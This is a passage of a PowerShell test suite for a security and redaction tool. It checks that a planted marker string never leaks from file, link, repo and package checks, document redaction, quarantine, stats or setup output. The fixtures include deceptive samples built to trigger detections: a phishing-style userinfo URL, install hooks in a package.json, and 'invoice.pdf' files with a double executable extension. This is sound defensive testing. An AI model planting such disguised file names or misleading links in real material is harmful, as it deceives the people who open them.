    Assert-NoTaint (Get-EngineHits $r 'check-file') 'check-file zip'
}

Invoke-Case 'T-TAINT check-link URL path and query (plain): verdict safe, check_link row' {
    $r = Invoke-Engine 'check-link' @('-Url', ('https://example.com/' + $M + '/page?ref=' + $M + '&id=' + $Ml), '-Json')
    $o = Assert-EngineRun $r 'check-link' 'check_link' 'check-link plain'
    Assert-Equal 'example.com' ([string]$o.host_ascii) 'check-link plain: host'
    Assert-NoTaint (Get-EngineHits $r 'check-link') 'check-link plain'
}

Invoke-Case 'T-TAINT check-link URL path and query (with a userinfo finding): findings present, check_link row' {
    $r = Invoke-Engine 'check-link' @('-Url', ('https://example.com' + [char]64 + 'login.test/' + $M + '/x?next=' + $M), '-Json')
    $o = Assert-EngineRun $r 'check-link' 'check_link' 'check-link finding'
    Assert-True (@($o.findings).Count -ge 1) 'check-link finding: at least one finding'
    Assert-True ([string]$o.verdict -ne 'safe') 'check-link finding: verdict is not safe'
    Assert-NoTaint (Get-EngineHits $r 'check-link') 'check-link finding'
}

Invoke-Case 'T-TAINT check-repo folder (marker in folder name, file names and content): verdict caution (R-AUTO-01), check_repo row' {
    $repo = Join-Path $script:Samples ($M + '-repo')
    Write-TestFile (Join-Path $repo 'package.json') ('{"name":"' + $Ml + '","version":"1.0.0","scripts":{"postinstall":"node ' + $M + '.js"}}')
    Write-TestFile (Join-Path $repo ($M + '.js')) ('console.log("' + $M + '");' + "`n")
    Write-TestFile (Join-Path $repo ('src\' + $M + '-util.js')) ('module.exports = "' + $M + '";' + "`n")
    Write-TestFile (Join-Path $repo 'README.md') ('# ' + $M + "`n")
    Write-TestFile (Join-Path $repo ('packages\' + $M + '-pkg\package.json')) '{"name":"inner-pkg","version":"1.0.0","scripts":{"preinstall":"node setup.js"}}'
    $r = Invoke-Engine 'check-repo' @('-Path', $repo, '-Json')
    $o = Assert-EngineRun $r 'check-repo' 'check_repo' 'check-repo'
    Assert-Equal 'caution' ([string]$o.verdict) 'check-repo: verdict'
    Assert-True (@($o.findings | ForEach-Object { [string]$_.rule_id }) -contains 'R-AUTO-01') 'check-repo: R-AUTO-01 finding'
    Assert-True (@($o.findings | Where-Object { Test-Tainted ([string]$_.location) }).Count -ge 1) 'check-repo: a finding location names the marker folder (the location exception is exercised)'
    Assert-True ([int]$o.files_scanned -ge 4) 'check-repo: files scanned'
    Assert-Equal $false ([bool]$o.online_lookup.enabled) 'check-repo: online lookup off'
    Assert-NoTaint (Get-EngineHits $r 'check-repo') 'check-repo'
}

Invoke-Case 'T-TAINT check-package name (offline): verdict safe, check_package row' {
    $r = Invoke-Engine 'check-package' @('-Ecosystem', 'npm', '-Name', $Ml, '-Json')
    $o = Assert-EngineRun $r 'check-package' 'check_package' 'check-package'
    Assert-Equal 'safe' ([string]$o.verdict) 'check-package: verdict'
    Assert-Equal $false ([bool]$o.online_lookup.enabled) 'check-package: online lookup off'
    Assert-Equal 0 ([int]$o.online_lookup.sent_count) 'check-package: nothing sent'
    Assert-NoTaint (Get-EngineHits $r 'check-package') 'check-package'
}

# ---------------------------------------------------------------- redact (03-features 5.7)
# The marker is planted where personal data stands: name and address fields, an e-mail address, the user's name list.
# It must be gone from the copy as well; the words around it must still be there.

function Get-CopyHits {
    # Hit ids inside a redacted copy: the text, or every part of a docx / xlsx after inflating it in memory.
    param([string]$Path, [string]$What)
    if ($Path -notmatch '\.(docx|xlsx)$') { return @(Get-TextHits ('copy:' + $What) (Read-Utf8Text $Path)) }
    Add-Type -AssemblyName 'System.IO.Compression'
    $hits = @()
    $zip = New-Object System.IO.Compression.ZipArchive((New-Object System.IO.MemoryStream(, [System.IO.File]::ReadAllBytes($Path))))
    foreach ($e in $zip.Entries) {
        $m = New-Object System.IO.MemoryStream
        $in = $e.Open(); $in.CopyTo($m); $in.Dispose()
        $hits += @(Get-TextHits ('copy:' + $What + ':' + (Get-SafeSegment $e.FullName)) $script:Utf8NoBom.GetString($m.ToArray()))
        $script:CopyText += $script:Utf8NoBom.GetString($m.ToArray())
    }
    $zip.Dispose()
    return $hits
}

function Assert-Redacted {
    # One successful run: exit 0, verified, one redact event with the same total, marker nowhere, the plain word kept.
    param([string]$Path, [string]$What, [int]$AtLeast)
    $before = (Get-EngRows).Count
    $r = Invoke-Engine 'redact' @('-Path', $Path, '-NamesFile', $script:NameList, '-Json')
    Assert-Equal 0 $r.Code ($What + ': exit code')
    $o = ConvertFrom-OneJson $r.Stdout $What
    [void]$script:Kinds.Add('redact')
    $rows = Get-EngRows
    Assert-Equal ($before + 1) $rows.Count ($What + ': one event row')
    $last = $rows[$rows.Count - 1]
    Assert-Equal 'redact' ([string]$last.kind) ($What + ': event kind')
    Assert-Equal ([int]$o.total) ([int]$last.count) ($What + ': event count = total')
    Assert-Equal ([System.IO.Path]::GetExtension($Path)) ([string]$last.target_ext) ($What + ': event target_ext')
    Assert-True ([int]$o.total -ge $AtLeast) ($What + ': the planted values were found')
    Assert-Equal $true ([bool]$o.verified) ($What + ': verified')
    Assert-NoTaint (Get-EngineHits $r 'redact') $What
    $script:CopyText = ''
    Assert-NoTaint (Get-CopyHits ([string]$o.output_path) $What) ($What + ' copy')
    if ($script:CopyText.Length -eq 0) { $script:CopyText = Read-Utf8Text ([string]$o.output_path) }
    Assert-True ($script:CopyText.Contains('plainword')) ($What + ': the rest of the document is still there')
}

$script:NameList = Join-Path $script:Samples ($M + '-names.txt')
$script:RedactMail = $M + [char]64 + 'example.com'

Invoke-Case 'T-TAINT redact csv (marker in file name, name and address columns, e-mail, name list): copy verified, redact row, marker only in output_name / output_path' {
    Write-TestFile $script:NameList ($M + "`r`n")
    $p = Join-Path $script:Samples ($M + '-list.csv')
    Write-TestFile $p ("name,address,e-mail,note`r`nAlex " + $M + ',"1 ' + $M + ' Street",' + $script:RedactMail + ",plainword`r`nx,y,z,seen by " + $Ml + "`r`n")
    Assert-Redacted $p 'redact csv' 4
}

Invoke-Case 'T-TAINT redact docx (marker split over runs, in deleted text, a comment author, a property, a link): marker nowhere in any part' {
    $wns = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"'
    $half = $M.Substring(0, 9)
    $rest = $M.Substring(9)
    $body = '<w:p><w:r><w:t>plainword ' + $half + '</w:t></w:r><w:r><w:t>' + $rest + '</w:t></w:r></w:p><w:p><w:r><w:t>Name: ' + $M + ' Sample</w:t></w:r></w:p><w:p><w:del w:id="1" w:author="' + $M + '"><w:r><w:delText>' + $script:RedactMail + '</w:delText></w:r></w:del></w:p>'
    $ct = '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>'
    $rel = '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/{0}" Target="{1}"{2}/></Relationships>'
    $parts = @(
        @{ Name = '[Content_Types].xml'; Data = $script:Utf8NoBom.GetBytes($ct) },
        @{ Name = '_rels/.rels'; Data = $script:Utf8NoBom.GetBytes(($rel -f 'officeDocument', 'word/document.xml', '')) },
        @{ Name = 'word/document.xml'; Data = $script:Utf8NoBom.GetBytes('<w:document ' + $wns + '><w:body>' + $body + '</w:body></w:document>') },
        @{ Name = 'word/_rels/document.xml.rels'; Data = $script:Utf8NoBom.GetBytes(($rel -f 'hyperlink', ('mailto:' + $script:RedactMail), ' TargetMode="External"')) },
        @{ Name = 'docProps/core.xml'; Data = $script:Utf8NoBom.GetBytes('<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:creator>' + $M + '</dc:creator></cp:coreProperties>') })
    $script:TaintDocx = Join-Path $script:Samples ($M + '-doc.docx')
    [void](Write-PcgTestBytes -Path $script:TaintDocx -Bytes (New-PcgTestZipBytes -Entries $parts))
    Assert-Redacted $script:TaintDocx 'redact docx' 4
}

Invoke-Case 'T-TAINT redact xlsx (marker in a name column, a formula result, a sheet name, a comment): marker nowhere in any part' {
    $sns = 'xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"'
    $od = 'application/vnd.openxmlformats-officedocument.spreadsheetml.'
    $ct = '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/xl/workbook.xml" ContentType="' + $od + 'sheet.main+xml"/><Override PartName="/xl/worksheets/sheet1.xml" ContentType="' + $od + 'worksheet+xml"/><Override PartName="/xl/sharedStrings.xml" ContentType="' + $od + 'sharedStrings+xml"/><Override PartName="/xl/comments1.xml" ContentType="' + $od + 'comments+xml"/></Types>'
    $r1 = '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/'
    $parts = @(
        @{ Name = '[Content_Types].xml'; Data = $script:Utf8NoBom.GetBytes($ct) },
        @{ Name = '_rels/.rels'; Data = $script:Utf8NoBom.GetBytes($r1 + 'officeDocument" Target="xl/workbook.xml"/></Relationships>') },
        @{ Name = 'xl/workbook.xml'; Data = $script:Utf8NoBom.GetBytes('<workbook ' + $sns + '><sheets><sheet name="' + $M + '" sheetId="1" r:id="rId1"/></sheets></workbook>') },
        @{ Name = 'xl/_rels/workbook.xml.rels'; Data = $script:Utf8NoBom.GetBytes($r1 + 'worksheet" Target="worksheets/sheet1.xml"/></Relationships>') },
        @{ Name = 'xl/sharedStrings.xml'; Data = $script:Utf8NoBom.GetBytes('<sst ' + $sns + '><si><t>name</t></si><si><t>' + $M + '</t></si><si><t>plainword</t></si><si><t>note</t></si></sst>') },
        @{ Name = 'xl/comments1.xml'; Data = $script:Utf8NoBom.GetBytes('<comments ' + $sns + '><authors><author>' + $M + '</author></authors><commentList><comment ref="A1" authorId="0"><text><t>' + $M + '</t></text></comment></commentList></comments>') },
        @{ Name = 'xl/worksheets/sheet1.xml'; Data = $script:Utf8NoBom.GetBytes('<worksheet ' + $sns + '><sheetData><row r="1"><c r="A1" t="s"><v>0</v></c><c r="B1" t="s"><v>3</v></c></row><row r="2"><c r="A2" t="s"><v>1</v></c><c r="B2" t="str"><f>A2&amp;" ' + $M + '"</f><v>' + $M + ' ' + $M + '</v></c></row><row r="3"><c r="B3" t="s"><v>2</v></c></row></sheetData></worksheet>') })
    $p = Join-Path $script:Samples ($M + '-book.xlsx')
    [void](Write-PcgTestBytes -Path $p -Bytes (New-PcgTestZipBytes -Entries $parts))
    Assert-Redacted $p 'redact xlsx' 3
}

Invoke-Case 'T-TAINT redact places to check (marker beside a name with a title, in an unknown label, in the name of a sheet): places and kinds only, no value' {
    # Without the name list: the marker stays in the copy, and what is reported about it is where it is.
    $name = [regex]::Unescape('\uB9C8\uD604\uC218')
    $boss = [regex]::Unescape('\uACFC\uC7A5')
    $label = [regex]::Unescape('\uC774\uB984\uD45C\uAE30')
    $p = Join-Path $script:Samples ($M + '-spots.txt')
    Write-TestFile $p ($M + ' ' + $name + ' ' + $boss + "`r`n" + $label + ': ' + $name + "`r`n" + $M + " 110234567890`r`n")
    $sns = 'xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"'
    $od = 'application/vnd.openxmlformats-officedocument.spreadsheetml.'
    $r1 = '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/'
    $parts = @(
        @{ Name = '[Content_Types].xml'; Data = $script:Utf8NoBom.GetBytes('<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/xl/workbook.xml" ContentType="' + $od + 'sheet.main+xml"/><Override PartName="/xl/worksheets/sheet1.xml" ContentType="' + $od + 'worksheet+xml"/></Types>') },
        @{ Name = '_rels/.rels'; Data = $script:Utf8NoBom.GetBytes($r1 + 'officeDocument" Target="xl/workbook.xml"/></Relationships>') },
        @{ Name = 'xl/workbook.xml'; Data = $script:Utf8NoBom.GetBytes('<workbook ' + $sns + '><sheets><sheet name="' + $M + '" sheetId="1" r:id="rId1"/></sheets></workbook>') },
        @{ Name = 'xl/_rels/workbook.xml.rels'; Data = $script:Utf8NoBom.GetBytes($r1 + 'worksheet" Target="worksheets/sheet1.xml"/></Relationships>') },
        @{ Name = 'xl/worksheets/sheet1.xml'; Data = $script:Utf8NoBom.GetBytes('<worksheet ' + $sns + '><sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>' + $M + ' ' + $name + ' ' + $boss + '</t></is></c></row></sheetData></worksheet>') })
    $q = Join-Path $script:Samples ($M + '-spots.xlsx')
    [void](Write-PcgTestBytes -Path $q -Bytes (New-PcgTestZipBytes -Entries $parts))
    foreach ($c in @(@($p, 3), @($q, 1))) {
        $r = Invoke-Engine 'redact' @('-Path', $c[0], '-Json')
        Assert-Equal 0 $r.Code 'exit code'
        $o = ConvertFrom-OneJson $r.Stdout 'redact places'
        [void]$script:Kinds.Add('redact')
        Assert-Equal $c[1] ([int]$o.review_total) 'places'
        Assert-Equal $c[1] @($o.review_spots).Count 'entries'
        foreach ($s in $o.review_spots) {
            Assert-Equal 'where,kind,count' (@($s.PSObject.Properties | ForEach-Object { $_.Name }) -join ',') 'fields of an entry'
            Assert-True (@('NAME', 'ADDR', 'PHONE', 'ACCT', 'EMAIL', 'NUMBER') -ccontains [string]$s.kind) 'kind'
        }
        # output_name and output_path carry the name of the file; nothing else may.
        Assert-NoTaint (Get-EngineHits $r 'redact') 'redact places'
        foreach ($v in @($name, $label, '110234567890')) { Assert-True (($r.Stdout + $r.Stderr).IndexOf($v) -lt 0) 'a value or a label is in the output' }
    }
}

Invoke-Case 'T-TAINT redact refusals (marker in a damaged docx, an unsupported file, a bad name list, a missing path): exit 1, stderr one line without the marker, no event row' {
    $before = (Get-EngRows).Count
    $bad = Join-Path $script:Samples ($M + '-bad.docx')
    [void](Write-PcgTestBytes -Path $bad -Bytes (New-PcgTestZipBytes -Entries @(@{ Name = '[Content_Types].xml'; Data = $script:Utf8NoBom.GetBytes('<' + $M + '>') }, @{ Name = '_rels/.rels'; Data = $script:Utf8NoBom.GetBytes('<' + $M + '>') })))
    $odd = Join-Path $script:Samples ($M + '-odd.hwp')
    Write-TestFile $odd $M
    $list = Join-Path $script:Samples ($M + '-badnames.txt')
    [System.IO.File]::WriteAllBytes($list, [byte[]]($script:Utf8NoBom.GetBytes($M) + @(0xFF, 0xFE, 0xFF)))
    foreach ($a in @(@('-Path', $bad), @('-Path', $odd), @('-Path', $script:TaintDocx, '-NamesFile', $list), @('-Path', (Join-Path $script:Samples ($M + '-none.txt'))), @('-Path', $bad, $M))) {
        $r = Invoke-Engine 'redact' $a
        Assert-Equal 1 $r.Code 'refusal: exit code'
        Assert-Equal 0 $r.Stdout.Length 'refusal: stdout is empty'
        Assert-Equal 1 @($r.Stderr.Trim() -split "`n").Count 'refusal: one line on stderr'
        Assert-NoTaint (Get-EngineHits $r 'redact') 'redact refusal'
    }
    Assert-Equal $before (Get-EngRows).Count 'refusal: no event row'
}

# ---------------------------------------------------------------- quarantine

$script:QuarPs1 = Join-Path $script:RepoRoot 'skills\quarantine\scripts\quarantine.ps1'

function Invoke-Quar {
    param([string[]]$ArgList)
    return (Invoke-Ps $script:QuarPs1 $ArgList $script:EngHome @{} $script:Work)
}

function Get-QuarHits {
    param($R, [string]$Action)
    $hits = @()
    $hits += @(Get-TextHits ('skill:quarantine-' + $Action + ':stdout') $R.Stdout)
    $hits += @(Get-TextHits ('skill:quarantine-' + $Action + ':stderr') $R.Stderr)
    return $hits
}

function Assert-NewKind {
    param([string]$Kind, [string]$What)
    [void]$script:Kinds.Add($Kind)
    $rows = Get-EngRows
    Assert-Equal $script:Kinds.Count $rows.Count ($What + ': event rows so far')
    Assert-Equal $Kind ([string]$rows[$rows.Count - 1].kind) ($What + ': event kind')
    return $rows[$rows.Count - 1]
}

Invoke-Case 'T-TAINT quarantine move (marker file name and content, student_request) then restore: moved / restored, quarantine + restore rows' {
    $p = Join-Path $script:Samples ($M + '-keep.txt')
    Write-TestFile $p ('keep ' + $M + "`r`n")
    $r = Invoke-Quar @('-Action', 'move', '-Path', $p, '-Reason', 'student_request')
    Assert-Equal 0 $r.Code 'move: exit code'
    $o = ConvertFrom-OneJson $r.Stdout 'move'
    Assert-Equal 'moved' ([string]$o.result) 'move: result'
    Assert-True (-not [System.IO.File]::Exists($p)) 'move: file left its folder'
    [void](Assert-NewKind 'quarantine' 'move')
    Assert-NoTaint (Get-QuarHits $r 'move') 'quarantine move'
    # list while the item is in the box (list writes no event)
    $rl = Invoke-Quar @('-Action', 'list')
    Assert-Equal 0 $rl.Code 'list: exit code'
    $ol = ConvertFrom-OneJson $rl.Stdout 'list'
    Assert-Equal 'listed' ([string]$ol.result) 'list: result'
    Assert-Equal 1 @($ol.entries).Count 'list: one item in the box'
    Assert-Equal $script:Kinds.Count (Get-EngRows).Count 'list: no event row'
    Assert-NoTaint (Get-QuarHits $rl 'list') 'quarantine list'
    $leaf = Split-Path -Leaf ([string]$o.entry.quarantine_path)
    $r2 = Invoke-Quar @('-Action', 'restore', '-Id', $leaf)
    Assert-Equal 0 $r2.Code 'restore: exit code'
    $o2 = ConvertFrom-OneJson $r2.Stdout 'restore'
    Assert-Equal 'restored' ([string]$o2.result) 'restore: result'
    Assert-True ([System.IO.File]::Exists($p)) 'restore: file is back'
    [void](Assert-NewKind 'restore' 'restore')
    Assert-NoTaint (Get-QuarHits $r2 'restore') 'quarantine restore'
}

Invoke-Case 'T-TAINT quarantine move + delete -Id of a danger box item (marker zip name, entry name and content; F-ARC-02): moved / deleted, quarantine + delete rows' {
    # A box item is judged by content (its name became <sha8>_<name>.quarantined), so the sample is a zip
    # holding a double-extension entry (content rule F-ARC-02), as in t_quarantine_del.ps1.
    $p = Join-Path $script:Samples ($M + '-box.zip')
    $data = $script:Utf8NoBom.GetBytes('hello ' + $M)
    [void](Write-PcgTestBytes -Path $p -Bytes (New-PcgTestZipBytes -Entries @(@{ Name = ($M + '-invoice.pdf' + $script:DblExe); Data = $data })))
    $r = Invoke-Quar @('-Action', 'move', '-Path', $p)
    Assert-Equal 0 $r.Code 'move danger: exit code'
    $o = ConvertFrom-OneJson $r.Stdout 'move danger'
    Assert-Equal 'moved' ([string]$o.result) 'move danger: result'
    [void](Assert-NewKind 'quarantine' 'move danger')
    Assert-NoTaint (Get-QuarHits $r 'move') 'quarantine move danger'
    $q = [string]$o.entry.quarantine_path
    $r2 = Invoke-Quar @('-Action', 'delete', '-Id', (Split-Path -Leaf $q))
    Assert-Equal 0 $r2.Code 'delete -Id: exit code'
    $o2 = ConvertFrom-OneJson $r2.Stdout 'delete -Id'
    Assert-Equal 'deleted' ([string]$o2.result) ('delete -Id: result (stop_reason ' + [string]$o2.stop_reason + ')')
    Assert-True (@($o2.check.danger_rule_ids) -contains 'F-ARC-02') 'delete -Id: danger rule F-ARC-02'
    Assert-Equal 'danger' ([string]$o2.check.verdict) 'delete -Id: check verdict'
    Assert-True (-not [System.IO.File]::Exists($q)) 'delete -Id: box item is gone'
    $row = Assert-NewKind 'delete' 'delete -Id'
    Assert-True (@($row.rule_ids).Count -ge 1) 'delete -Id: event has rule ids'
    Assert-NoTaint (Get-QuarHits $r2 'delete') 'quarantine delete -Id'
}

Invoke-Case 'T-TAINT quarantine delete -Path of a danger file (marker name): deleted, delete row' {
    $p = Join-Path $script:Samples ($M + '-b-invoice.pdf' + $script:DblExe)
    [void](Write-PcgTestText -Path $p -Text ('not a program' + "`r`n"))
    $r = Invoke-Quar @('-Action', 'delete', '-Path', $p)
    Assert-Equal 0 $r.Code 'delete -Path: exit code'
    $o = ConvertFrom-OneJson $r.Stdout 'delete -Path'
    Assert-Equal 'deleted' ([string]$o.result) 'delete -Path: result'
    Assert-True (-not [System.IO.File]::Exists($p)) 'delete -Path: file is gone'
    [void](Assert-NewKind 'delete' 'delete -Path')
    Assert-NoTaint (Get-QuarHits $r 'delete') 'quarantine delete -Path'
}

# ---------------------------------------------------------------- stats (environment values carry the marker)

$script:StatsPs1 = Join-Path $script:RepoRoot 'skills\stats\scripts\stats.ps1'
$script:EnvProf = New-TestFolder ($M + '-userprof')
$script:TaintEnv = @{
    USERPROFILE = $script:EnvProf
    HOME = $script:EnvProf
    USERNAME = $M
    XDG_CONFIG_HOME = (Join-Path $script:EnvProf ($M + '-xdg'))
    CLAUDE_CODE_GIT_BASH_PATH = (Join-Path $script:EnvProf ($M + '-bash\bash' + $script:DblExe))
}

function Invoke-Stats {
    param([string[]]$ArgList)
    return (Invoke-Ps $script:StatsPs1 $ArgList $script:EngHome $script:TaintEnv $script:Work)
}

function Get-StatsHits {
    param($R, [string]$Action)
    $hits = @()
    $hits += @(Get-TextHits ('stats:' + $Action + ':stdout') $R.Stdout)
    $hits += @(Get-TextHits ('stats:' + $Action + ':stderr') $R.Stderr)
    return $hits
}

Invoke-Case 'T-TAINT stats feedback / summary / share (state folder and profile named with the marker): counts match the event rows' {
    $r = Invoke-Stats @('-Action', 'feedback', '-Type', 'helpful')
    Assert-Equal 0 $r.Code 'feedback: exit code'
    [void](ConvertFrom-OneJson $r.Stdout 'feedback')
    [void](Assert-NewKind 'feedback' 'feedback')
    Assert-NoTaint (Get-StatsHits $r 'feedback') 'stats feedback'
    $rows = Get-EngRows
    $r2 = Invoke-Stats @('-Action', 'summary', '-Days', '0')
    Assert-Equal 0 $r2.Code 'summary: exit code'
    $o2 = ConvertFrom-OneJson $r2.Stdout 'summary'
    Assert-Equal $true ([bool]$o2.has_data) 'summary: has_data'
    Assert-Equal $rows.Count ([int]$o2.total) 'summary: total = event rows'
    Assert-Equal 0 ([int]$o2.skipped_lines) 'summary: no skipped lines'
    Assert-Equal 2 ([int]$o2.by_kind.check_file) 'summary: check_file count'
    Assert-Equal 2 ([int]$o2.by_kind.check_link) 'summary: check_link count'
    Assert-Equal 2 ([int]$o2.by_kind.delete) 'summary: delete count'
    Assert-NoTaint (Get-StatsHits $r2 'summary') 'stats summary'
    $r3 = Invoke-Stats @('-Action', 'share', '-Days', '0')
    Assert-Equal 0 $r3.Code 'share: exit code'
    $o3 = ConvertFrom-OneJson $r3.Stdout 'share'
    Assert-Equal $true ([bool]$o3.has_data) 'share: has_data'
    Assert-True ([int]$o3.checks_total -ge 4) 'share: checks_total counts the engine runs'
    Assert-NoTaint (Get-StatsHits $r3 'share') 'stats share'
}

Invoke-Case 'T-TAINT engine state folder: event kinds in order, ledger rows, marker only in ledger original_path / quarantine_path' {
    $rows = Get-EngRows
    Assert-Equal ($script:Kinds -join ',') ((@($rows) | ForEach-Object { [string]$_.kind }) -join ',') 'event kinds in order'
    foreach ($row in $rows) { Assert-True ($null -eq $row.hook) 'engine and skill rows have no hook name' }
    $ledger = Join-Path $script:EngHome 'quarantine\ledger.jsonl'
    Assert-True ([System.IO.File]::Exists($ledger)) 'ledger exists'
    $lrows = @((Read-Utf8Text $ledger) -split "`n" | Where-Object { $_.Trim().Length -gt 0 })
    Assert-True ($lrows.Count -ge 3) 'ledger has the move, restore and delete rows'
    $lh = @(Get-TextHits 'ledger' (Read-Utf8Text $ledger) -Lines)
    Assert-True ($lh -contains 'ledger:original_path') 'ledger original_path holds the marker (the exception is real)'
    Assert-NoTaint (Get-HomeHits $script:EngHome 'enghome') 'engine state folder'
}

# ---------------------------------------------------------------- setup (environment values carry the marker)

$script:SetupPs1 = Join-Path $script:RepoRoot 'skills\setup\scripts\setup-check.ps1'
$script:SetupHome = New-TestFolder ($M + '-setuphome')

function Invoke-Setup {
    param([string[]]$ArgList)
    return (Invoke-Ps $script:SetupPs1 $ArgList $script:SetupHome $script:TaintEnv $script:Work)
}

function Get-SetupHits {
    param($R, [string]$Action)
    $hits = @()
    $hits += @(Get-TextHits ('skill:setup-' + $Action + ':stdout') $R.Stdout)
    $hits += @(Get-TextHits ('skill:setup-' + $Action + ':stderr') $R.Stderr)
    return $hits
}

Invoke-Case 'T-TAINT setup check / init-config (marker e-mail) / selftest-mark with marker environment values: 10 items, config created, marker nowhere' {
    $r = Invoke-Setup @('-Action', 'check')
    Assert-Equal 0 $r.Code 'check: exit code'
    $o = ConvertFrom-OneJson $r.Stdout 'check'
    Assert-Equal 10 @($o.items).Count 'check: 10 items'
    foreach ($it in @($o.items)) { Assert-True (@('ok', 'warn', 'bad', 'unknown') -ccontains [string]$it.status) 'check: item status value' }
    Assert-NoTaint (Get-SetupHits $r 'check') 'setup check'
    $email = 'student.' + $Ml + [char]64 + 'example.com'
    $r2 = Invoke-Setup @('-Action', 'init-config', '-Email', $email)
    Assert-Equal 0 $r2.Code 'init-config: exit code'
    [void](ConvertFrom-OneJson $r2.Stdout 'init-config')
    $cfg = Join-Path $script:SetupHome 'config.json'
    Assert-True ([System.IO.File]::Exists($cfg)) 'init-config: config.json created'
    Assert-True ((Read-Utf8Text $cfg).Contains($email)) 'init-config: the address went into protected_emails (the planted value was used)'
    Assert-NoTaint (Get-SetupHits $r2 'init-config') 'setup init-config'
    $r3 = Invoke-Setup @('-Action', 'selftest-mark')
    Assert-Equal 0 $r3.Code 'selftest-mark: exit code'
    $o3 = ConvertFrom-OneJson $r3.Stdout 'selftest-mark'
    Assert-True (-not [string]::IsNullOrEmpty([string]$o3.now)) 'selftest-mark: now'
    Assert-NoTaint (Get-SetupHits $r3 'selftest-mark') 'setup selftest-mark'
    Assert-NoTaint (Get-HomeHits $script:SetupHome 'setuphome') 'setup state folder'
}

Write-Host 'SKIP T-TAINT explain (n/a: skills\explain has no script; the skill only reads rule files, nothing runs that could carry an environment value)'

# ---------------------------------------------------------------- known leaks (strict expected failures)

foreach ($k in $script:KnownLeaks) {
    Invoke-Case ('T-TAINT known leak (expected failure, strict) - ' + $k.Id + ' - ' + $k.Why) {
        Assert-True ($script:Observed.Contains($k.Id)) ('known leak no longer observed - fixed? remove it from the known leak list: ' + $k.Id)
    }
}

Invoke-Case 'T-TAINT known leak entries are unique and none is also an exception' {
    $ids = @($script:KnownLeaks | ForEach-Object { $_.Id })
    Assert-Equal $ids.Count (@($ids | Sort-Object -Unique)).Count 'known leak ids are unique'
    foreach ($id in $ids) { Assert-True (-not (Test-Excepted $id)) ('a known leak is also an exception: ' + $id) }
}

$script:Watch0.Stop()
$nEx = @($script:Observed | Where-Object { Test-Excepted $_ }).Count
$nKl = @($script:Observed | Where-Object { Test-KnownLeak $_ }).Count
Write-Host ('NOTE T-TAINT observed hit places: ' + $script:Observed.Count + ' (exceptions ' + $nEx + ', known leaks ' + $nKl + ')')
Write-Host ('NOTE T-TAINT runtime ' + [Math]::Round($script:Watch0.Elapsed.TotalSeconds, 1) + 's')
Complete-Tests
